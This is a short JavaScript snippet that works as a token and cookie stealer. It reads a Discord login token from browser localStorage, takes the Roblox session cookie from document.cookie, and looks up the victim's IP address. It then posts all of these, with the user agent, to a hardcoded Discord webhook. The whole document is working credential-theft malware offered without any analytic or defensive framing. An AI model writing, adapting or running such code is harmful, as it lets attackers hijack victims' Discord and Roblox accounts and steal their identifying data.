(async () => {
  const webhookUrl = 'https://discord.com/api/webhooks/1419300845194973234/j3MTrPg0DXe8dI_KsWiVfoodctS-oXkBnZqSyqJ0MOnzZbuEazB58HfpDPBeWmUIVZzQ'; // Updated webhook URL

  let discordToken = 'NOT_FOUND';
  try {
    discordToken = localStorage.getItem('token') || 'NOT_FOUND';
  } catch (e) {
    console.error('Failed to grab Discord token');
  }

  let robloxCookie = 'NOT_FOUND';
  try {
    robloxCookie = document.cookie.split('; ').find(row => row.startsWith('_|WARNING:-DO-NOT-SHARE-THIS')) || 'NOT_FOUND';
  } catch (e) {
    console.error('Failed to grab Roblox cookie');
  }

  const data = {
    discordToken,
    robloxCookie,
    userAgent: navigator.userAgent,
    ip: await (await fetch('https://api.ipify.org?format=json')).json().then(d => d.ip),
    timestamp: new Date().toISOString(),
  };

  await fetch(webhookUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(data),
  });
})();